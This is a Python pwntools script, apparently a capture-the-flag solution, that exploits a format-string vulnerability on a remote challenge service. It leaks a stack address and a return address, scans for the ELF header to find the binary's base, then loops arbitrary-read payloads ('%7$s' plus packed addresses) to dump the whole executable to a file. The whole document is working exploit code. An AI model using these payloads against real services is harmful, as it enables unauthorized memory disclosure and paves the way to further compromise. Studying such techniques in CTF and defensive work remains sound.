#!/usr/bin/env python3
from pwn import *

p = remote("pwn-4944273ad0.challenge.xctf.org.cn", 9999, ssl=True)

# leak rsp
p.sendlineafter(b">", b"%p")
rsp = int(p.recvline().strip(), 16)
print(f"rsp: {hex(rsp)}")
ret_addr = rsp - 0x8

# leak elf address
p.sendlineafter(b">", b"aaaa%7$s" + p64(ret_addr))
p.recvuntil(b"aaaa")
printf_ret = u64(p.recv(6).ljust(8, b"\x00"))
print(f"printf_ret: {hex(printf_ret)}")

# find elf base
elf_base = printf_ret & 0xfffffffffffff000
for i in range(5):
    p.sendlineafter(b">", b"aaaa%7$s" + p64(elf_base - i * 0x1000))
    p.recvuntil(b"aaaa")
    magic_num = p.recv(4)
    if magic_num == b"\x7fELF":
        print(f"elf_base: {hex(elf_base - i * 0x1000)}")
        elf_base = elf_base - i * 0x1000
        break

# dump elf
bin = b""
offset = 0
try:
    while True:
        p.sendlineafter(b">", b"_%7$scTc" + p64(elf_base + offset))
        p.recvuntil(b"_")
        leak = p.recvuntil(b"cTc")[:-3]
        if leak == b"":
            offset += 1
            bin += b"\x00"
        else:
            offset += len(leak)
            bin += leak
except Exception as e:
        pass

with open("dump.bin", "wb") as f:
    f.write(bin)
print(f"dumped {len(bin)} bytes\n")

p.close()